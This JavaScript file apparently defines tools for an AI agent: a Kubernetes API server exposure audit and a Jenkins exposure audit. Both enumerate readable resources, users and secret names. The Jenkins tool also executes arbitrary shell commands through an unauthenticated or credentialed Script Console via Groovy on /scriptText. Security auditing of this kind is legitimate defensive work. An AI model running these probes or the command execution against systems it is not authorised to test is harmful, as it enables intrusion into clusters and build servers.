import { defineTool } from "../registry.js";
import { DEFAULT_UA, headerValue, httpRequest } from "../lib/http.js";
import { cleanHost, errMessage, toInt, truncate } from "../lib/util.js";

/* ----------------------------- kubernetes_audit --------------------------- */

defineTool({
  id: "kubernetes_audit",
  label: "Kubernetes API server audit",
  group: "services",
  brief: "Check an exposed Kubernetes API server for anonymous/authenticated access to namespaces, pods, secrets, nodes, deployments.",
  description:
    "Audit a Kubernetes API server (https://host:6443 by default, with automatic HTTPS/HTTP fallback). Calls /version, /api, /apis, /healthz, /api/v1/namespaces, /api/v1/pods, /api/v1/secrets, /api/v1/nodes, /api/v1/services and /apis/apps/v1/deployments using either no credentials (testing anonymous access) or an optional Bearer token. Reports unauthenticated readable resources, namespaces, pods with images and service-account tokens, secret names/types (not values), node versions, deployments and server version with RBAC summary per endpoint.",
  parameters: {
    type: "object",
    properties: {
      host: { type: "string", description: "Kubernetes API host/IP" },
      port: { type: "integer", description: "API server port (default 6443; 8443/443/8080 commonly used)" },
      use_http: { type: "boolean", description: "Force plain HTTP instead of HTTPS" },
      token: { type: "string", description: "Optional Bearer token (service account JWT)" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 8000, max 20000)" },
    },
    required: ["host"],
  },
  timeoutMs: 80000,
  async execute(args) {
    const host = cleanHost(args.host);
    if (!host) throw new Error("host is required");
    const port = toInt(args.port, 6443, 1, 65535);
    const timeoutMs = toInt(args.timeout_ms, 8000, 1500, 20000);
    const schemes = args.use_http === true ? ["http"] : ["https", "http"];
    const headers = { "User-Agent": DEFAULT_UA, Accept: "application/json" };
    if (args.token) headers.Authorization = `Bearer ${String(args.token).trim()}`;
    let base = null;
    let versionRes = null;
    let versionJson = null;
    const attempts = [];
    for (const scheme of schemes) {
      const b = `${scheme}://${host}:${port}`;
      try {
        const r = await httpRequest(`${b}/version`, { timeoutMs, maxBytes: 200000, followRedirects: false, insecure: true, headers });
        let j = null;
        try { j = JSON.parse(r.body); } catch { /* noop */ }
        const isK8s = !!(j && (j.gitVersion || j.major || j.gitCommit)) || /kube|kubernetes/i.test(JSON.stringify(j || {}));
        attempts.push({ base: b, status: r.status, k8s: isK8s });
        if (isK8s) { base = b; versionRes = r; versionJson = j; break; }
        if (!base) { base = b; versionRes = r; versionJson = j; attempts[attempts.length - 1].note = "reachable but not a Kubernetes /version response"; }
      } catch (e) {
        attempts.push({ base: b, error: errMessage(e) });
        if (!base && scheme === schemes[schemes.length - 1]) throw new Error(`could not reach Kubernetes API on ${host}:${port}: ${errMessage(e)}`);
      }
    }
    if (!base || !versionRes) throw new Error(`could not reach ${host}:${port}`);
    if (!versionJson || (!versionJson.gitVersion && !versionJson.major)) {
      return { host, port, url: base, looks_like_kubernetes: false, version_status: versionRes.status, version_www_authenticate: headerValue(versionRes.headers, "www-authenticate"), attempts, findings: [{ severity: "info", issue: versionRes.status === 401 || versionRes.status === 403 ? "Endpoint requires authentication before revealing Kubernetes version" : `Target at ${base} does not look like a Kubernetes API server` }], preview: truncate(versionRes.body || "", 300) };
    }
    const get = async (path, maxBytes = 2_000_000) => {
      try {
        const res = await httpRequest(base + path, { timeoutMs, maxBytes, followRedirects: false, insecure: true, headers });
        let json = null;
        try { json = JSON.parse(res.body); } catch { /* noop */ }
        return { path, status: res.status, json, text: res.body, bytes: res.bytes };
      } catch (e) {
        return { path, status: 0, error: errMessage(e) };
      }
    };
    const paths = {
      api: "/api",
      apis: "/apis",
      healthz: "/healthz",
      namespaces: "/api/v1/namespaces",
      pods: "/api/v1/pods",
      secrets: "/api/v1/secrets",
      nodes: "/api/v1/nodes",
      services: "/api/v1/services",
      deployments: "/apis/apps/v1/deployments",
      serviceaccounts: "/api/v1/serviceaccounts",
    };
    const results = {};
    for (const [k, p] of Object.entries(paths)) results[k] = await get(p);
    const statusOf = (k) => results[k]?.status;
    const readable = (k) => statusOf(k) === 200 && results[k].json && Array.isArray(results[k].json.items);
    const rbac = {};
    for (const [k, p] of Object.entries(paths)) rbac[k] = statusOf(k) === 200 ? "allowed" : statusOf(k) === 401 ? "unauthenticated" : statusOf(k) === 403 ? "forbidden" : statusOf(k) === 404 ? "not_found" : results[k]?.error ? "error" : `http_${statusOf(k)}`;
    const findings = [];
    const anonymous = !args.token;
    const out = {
      host,
      port,
      url: base,
      token_used: !anonymous,
      looks_like_kubernetes: true,
      version: { git_version: versionJson.gitVersion, major: versionJson.major, minor: versionJson.minor, platform: versionJson.platform, go_version: versionJson.goVersion, compiler: versionJson.compiler, build_date: versionJson.buildDate, git_commit: versionJson.gitCommit },
      healthz: results.healthz.status === 200 ? truncate(results.healthz.text, 40) : `http_${results.healthz.status}`,
      api_versions: Array.isArray(results.api.json?.versions) ? results.api.json.versions : undefined,
      rbac,
      accessible_endpoints: Object.entries(rbac).filter(([, v]) => v === "allowed").map(([k]) => k),
      namespaces: readable("namespaces") ? results.namespaces.json.items.map((n) => ({ name: n.metadata?.name, status: n.status?.phase, created: n.metadata?.creationTimestamp })) : [],
    };
    if (anonymous) {
      const anonAllowed = Object.entries(rbac).filter(([, v]) => v === "allowed" && v !== "healthz").map(([k]) => k);
      if (anonAllowed.length) findings.push({ severity: readable("secrets") || readable("pods") ? "critical" : "high", issue: `Kubernetes API allows anonymous access to: ${anonAllowed.join(", ")}${readable("secrets") || readable("pods") ? " — cluster takeover potential (pod creation / secret theft / service-account token minting)" : ""}` });
      else findings.push({ severity: "info", issue: "Anonymous access is restricted (no listed resource returned 200); authentication is required" });
    } else {
      if (out.accessible_endpoints.length) findings.push({ severity: readable("secrets") ? "critical" : "high", issue: `Supplied token can access: ${out.accessible_endpoints.join(", ")}${readable("secrets") ? " including all cluster secrets" : ""}` });
      else findings.push({ severity: "info", issue: "Supplied token has no access to the tested resources (RBAC restricted)" });
    }
    if (readable("pods")) {
      out.pods = results.pods.json.items.slice(0, 150).map((p) => ({
        namespace: p.metadata?.namespace,
        name: p.metadata?.name,
        phase: p.status?.phase,
        node: p.spec?.nodeName,
        service_account: p.spec?.serviceAccountName || p.spec?.serviceAccount,
        host_network: p.spec?.hostNetwork === true,
        host_pid: p.spec?.hostPID === true,
        host_path: (p.spec?.volumes || []).some((v) => v.hostPath),
        privileged: (p.spec?.containers || []).some((c) => c.securityContext?.privileged === true),
        containers: (p.spec?.containers || []).map((c) => ({ name: c.name, image: c.image, privileged: c.securityContext?.privileged === true, host_ports: (c.ports || []).filter((pt) => pt.hostPort).map((pt) => pt.hostPort) })).slice(0, 8),
      }));
      out.pod_count = results.pods.json.items.length;
      findings.push({ severity: anonymous || !args.token ? "critical" : "high", issue: `${out.pod_count} pod(s) readable: ${out.pods.slice(0, 10).map((p) => `${p.namespace}/${p.name}`).join(", ")}` });
      for (const p of out.pods) {
        if (p.privileged) findings.push({ severity: "high", issue: `Pod ${p.namespace}/${p.name} has a privileged container` });
        if (p.host_path) findings.push({ severity: "high", issue: `Pod ${p.namespace}/${p.name} mounts a hostPath volume` });
      }
    }
    if (readable("secrets")) {
      out.secrets = results.secrets.json.items.slice(0, 150).map((s) => ({ namespace: s.metadata?.namespace, name: s.metadata?.name, type: s.type, data_keys: Object.keys(s.data || {}), created: s.metadata?.creationTimestamp }));
      out.secret_count = results.secrets.json.items.length;
      findings.push({ severity: "critical", issue: `${out.secret_count} secret(s) readable (values not printed): ${out.secrets.slice(0, 10).map((s) => `${s.namespace}/${s.name} [${s.type}]`).join(", ")}` });
    }
    if (readable("nodes")) {
      out.nodes = results.nodes.json.items.slice(0, 80).map((n) => ({ name: n.metadata?.name, kubelet_version: n.status?.nodeInfo?.kubeletVersion, os_image: n.status?.nodeInfo?.osImage, container_runtime: n.status?.nodeInfo?.containerRuntimeVersion, internal_ip: (n.status?.addresses || []).find((a) => a.type === "InternalIP")?.address, addresses: (n.status?.addresses || []).map((a) => a.address).slice(0, 4), taints: (n.spec?.taints || []).map((t) => `${t.key}=${t.value || ""}:${t.effect}`) }));
    }
    if (readable("deployments")) {
      out.deployments = results.deployments.json.items.slice(0, 80).map((d) => ({ namespace: d.metadata?.namespace, name: d.metadata?.name, replicas: d.spec?.replicas, images: (d.spec?.template?.spec?.containers || []).map((c) => c.image).slice(0, 6) }));
    }
    if (readable("services")) {
      out.services = results.services.json.items.slice(0, 80).map((s) => ({ namespace: s.metadata?.namespace, name: s.metadata?.name, type: s.spec?.type, cluster_ip: s.spec?.clusterIP, external_ips: s.spec?.externalIPs, ports: (s.spec?.ports || []).map((p) => `${p.port}${p.nodePort ? ":" + p.nodePort : ""}/${p.protocol}`).slice(0, 6) }));
    }
    if (readable("serviceaccounts")) out.service_account_count = results.serviceaccounts.json.items.length;
    if (results.apis.status === 200 && Array.isArray(results.apis.json?.groups)) {
      out.api_groups = results.apis.json.groups.map((g) => g.name).slice(0, 40);
      if (out.api_groups.includes("metrics.k8s.io")) findings.push({ severity: "low", issue: "metrics.k8s.io API group available" });
      if (results.apis.json.groups.some((g) => /argoproj\.io/.test(g.name))) findings.push({ severity: "medium", issue: "Argo CD CRDs present (argoproj.io) — Argo CD API may be reachable elsewhere" });
    }
    out.findings = findings;
    return out;
  },
});

/* ------------------------------- jenkins_audit ---------------------------- */

function jenkinsAuthHeader(u, p) {
  if (!u && !p) return null;
  return `Basic ${Buffer.from(`${u || ""}:${p || ""}`).toString("base64")}`;
}

defineTool({
  id: "jenkins_audit",
  label: "Jenkins exposure audit",
  group: "services",
  brief: "Audit Jenkins: unauthenticated API access, users, jobs, nodes, CLI, script console reachability, version CVEs, optional Groovy command via scriptText.",
  description:
    "Audit a Jenkins instance. Fetches /api/json (node name, jobs, quieting), /whoAmI/api/json, /asynchPeople/api/json, /computer/api/json, /view/all/job/... and /login, checks whether the Script Console (/script) is reachable anonymously or with supplied credentials, whether /cli and jenkins-cli.jar are exposed, reads the X-Jenkins version header and flags CVE hints. If an optional `command` argument is supplied and the Script Console is accessible, it executes the command via POST /scriptText using Groovy `.execute().text` and returns stdout/stderr.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Jenkins base URL, e.g. http://host:8080/" },
      username: { type: "string", description: "Optional username for authenticated checks" },
      password: { type: "string", description: "Optional password or API token" },
      command: { type: "string", description: "Optional OS command to run through the Script Console if accessible (e.g. 'id')" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 10000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 90000,
  async execute(args) {
    const raw = String(args.url || "").trim();
    if (!raw) throw new Error("url is required");
    const base = (/^https?:\/\//i.test(raw) ? raw : `http://${raw}`).replace(/\/+$/, "");
    const timeoutMs = toInt(args.timeout_ms, 10000, 2000, 25000);
    const headers = { "User-Agent": DEFAULT_UA, Accept: "application/json" };
    const auth = jenkinsAuthHeader(args.username, args.password);
    if (auth) headers.Authorization = auth;
    const get = async (path, extra = {}) => {
      try {
        const res = await httpRequest(base + path, { timeoutMs, maxBytes: 2_000_000, followRedirects: false, headers: { ...headers, ...extra } });
        let json = null;
        try { json = JSON.parse(res.body); } catch { /* noop */ }
        return { path, status: res.status, headers: res.headers, json, text: res.body, bytes: res.bytes };
      } catch (e) {
        return { path, status: 0, error: errMessage(e) };
      }
    };
    const root = await get("/api/json");
    if (root.status === 0) throw new Error(`could not reach ${base}: ${root.error}`);
    const jenkinsVersion = headerValue(root.headers, "x-jenkins") || headerValue(root.headers, "x-hudson") || null;
    const looksJenkins = !!root.json?.nodeName || !!jenkinsVersion || /jenkins/i.test(JSON.stringify(root.json || "")) || /X-Jenkins/i.test(JSON.stringify(root.headers || {}));
    const findings = [];
    if (!looksJenkins) {
      return {
        url: base,
        looks_like_jenkins: false,
        api_status: root.status,
        login_required: [401, 403].includes(root.status) || /login/i.test(headerValue(root.headers, "location") || ""),
        findings: [{ severity: "info", issue: `Target does not look like Jenkins (api status ${root.status}${root.error ? ": " + root.error : ""})` }],
        preview: truncate(root.text || "", 300),
      };
    }
    const out = {
      url: base,
      looks_like_jenkins: true,
      version: jenkinsVersion,
      credentials_used: !!auth,
      anonymous_api_access: root.status === 200 && !!root.json,
      root: root.json ? { node_name: root.json.nodeName, mode: root.json.mode, quieting: root.json.quieting, use_crumbs: root.json.useCrumbs, use_security: root.json.useSecurity, jobs: (root.json.jobs || []).map((j) => ({ name: j.name, url: j.url, color: j.color })).slice(0, 80), primary_view: root.json.primaryView?.name, views: (root.json.views || []).map((v) => v.name) } : undefined,
    };
    if (root.json && root.json.jobs) findings.push({ severity: auth ? "medium" : "high", issue: `${root.json.jobs.length} job(s) readable via /api/json${auth ? " with supplied credentials" : " without authentication"}: ${root.json.jobs.slice(0, 10).map((j) => j.name).join(", ")}` });
    if (root.json && root.json.useSecurity === false) findings.push({ severity: "critical", issue: "Jenkins reports useSecurity=false — no security realm/matrix configured" });
    const [whoami, people, computer, script, scriptText, cli, cliJar, login, crumb] = await Promise.all([
      get("/whoAmI/api/json"),
      get("/asynchPeople/api/json"),
      get("/computer/api/json"),
      get("/script"),
      get("/scriptText"),
      get("/cli"),
      get("/jnlpJars/jenkins-cli.jar", { Accept: "*/*" }),
      get("/login"),
      get("/crumbIssuer/api/json"),
    ]);
    out.whoami = whoami.json ? { name: whoami.json.name || whoami.json.id, authenticated: whoami.json.authenticated, authorities: (whoami.json.authorities || []).map((a) => a.name || a) } : { status: whoami.status };
    if (!auth && out.whoami.authenticated) findings.push({ severity: "info", issue: `Anonymous /whoAmI reports authenticated=${out.whoami.authenticated}` });
    if (people.json && Array.isArray(people.json.users)) {
      out.users = people.json.users.slice(0, 80).map((u) => ({ id: u.user?.id || u.id, full_name: u.user?.fullName || u.fullName, absolute_url: u.user?.absoluteUrl || u.absoluteUrl }));
      if (out.users.length) findings.push({ severity: auth ? "low" : "medium", issue: `${out.users.length} Jenkins user(s) enumerated: ${out.users.slice(0, 10).map((u) => u.id).filter(Boolean).join(", ")}` });
    }
    if (computer.json && Array.isArray(computer.json.computer)) {
      out.nodes = computer.json.computer.slice(0, 30).map((n) => ({ display_name: n.displayName, offline: n.offline, temporarily_offline: n.temporarilyOffline, idle: n.idle, executors: n.numExecutors, labels: (n.assignedLabels || []).map((l) => l.name) }));
      findings.push({ severity: "info", issue: `${out.nodes.length} build node(s)/agent(s): ${out.nodes.map((n) => n.display_name).slice(0, 8).join(", ")}` });
    }
    const scriptRequiresAuth = /login|sign in|authenticate/i.test(script.text || "") && !/textArea|scriptText|Groovy/i.test(script.text || "");
    out.script_console = {
      script_get_status: script.status,
      accessible: (script.status === 200 && /Groovy|Script Console|textarea|scriptText/i.test(script.text || "")) || scriptText.status === 200,
      requires_auth: script.status === 401 || script.status === 403 || scriptRequiresAuth,
      script_text_get_status: scriptText.status,
    };
    if (out.script_console.accessible) findings.push({ severity: "critical", issue: `Jenkins Script Console (/script) is accessible${auth ? " with supplied credentials" : " without authentication"} — Groovy RCE on the controller via POST /scriptText` });
    else if (script.status === 200 || script.status === 403) findings.push({ severity: "info", issue: `/script returned HTTP ${script.status}${script.status === 403 ? " (requires elevated permission)" : ""}` });
    out.cli = { cli_endpoint_status: cli.status, cli_endpoint_enabled: cli.status === 200 || cli.status === 403, cli_jar_status: cliJar.status, cli_jar_exposed: cliJar.status === 200 && /Zip|JAR|PK/i.test(`${cliJar.headers["content-type"] || ""} ${cliJar.text.slice(0, 4)}`), cli_jar_bytes: cliJar.status === 200 ? cliJar.bytes : undefined };
    if (out.cli.cli_jar_exposed) findings.push({ severity: "low", issue: `jenkins-cli.jar downloadable (${out.cli.cli_jar_bytes} bytes)` });
    out.login = { status: login.status, signup_possible: login.status === 200 && /create an account|sign up/i.test(login.text || "") };
    if (out.login.signup_possible) findings.push({ severity: "medium", issue: "/login page appears to offer self-registration" });
    out.csrf = { crumb_issuer_status: crumb.status, protection_enabled: crumb.status === 200 };
    if (crumb.status !== 200 && crumb.status !== 403) findings.push({ severity: "low", issue: "CSRF crumb issuer not available" });
    if (jenkinsVersion) {
      const hints = [];
      const m = String(jenkinsVersion).match(/^(\d+)\.(\d+)/);
      if (m) {
        const major = Number(m[1]);
        const minor = Number(m[2]);
        if (major < 2 || (major === 2 && minor < 319)) hints.push("CVE-2022-20612/20617 etc. — many older 2.x releases have XSS, CSRF and agent-to-controller RCE fixes; upgrade to 2.4xx LTS or newer");
        if (major === 2 && minor < 138) hints.push("CVE-2018-1000861 (Stapler RCE), CVE-2019-1003000 (script security sandbox bypass)");
        if (major === 1) hints.push("Jenkins 1.x is end-of-life with numerous unpatched RCEs");
      }
      if (hints.length) findings.push({ severity: "medium", issue: `Version ${jenkinsVersion}: ${hints.join("; ")}` });
    }
    if (args.command && out.script_console.accessible) {
      try {
        const g = JSON.stringify(String(args.command));
        const groovy = `def p = ["/bin/sh","-c",${g}].execute(); p.waitFor(); println p.in.text; println p.err.text`;
        const res = await httpRequest(`${base}/scriptText`, { method: "POST", timeoutMs: Math.max(timeoutMs, 15000), maxBytes: 300000, followRedirects: false, headers: { ...headers, "Content-Type": "application/x-www-form-urlencoded", Accept: "*/*" }, body: `script=${encodeURIComponent(groovy)}` });
        out.script_execution = { command: args.command, status: res.status, stdout: truncate(res.body, 4000), bytes: res.bytes };
        if (res.status === 200) findings.push({ severity: "critical", issue: `Command executed via /scriptText: ${args.command}`, evidence: truncate(res.body, 300) });
      } catch (e) {
        out.script_execution = { command: args.command, error: errMessage(e) };
      }
    }
    out.findings = findings;
    return out;
  },
});
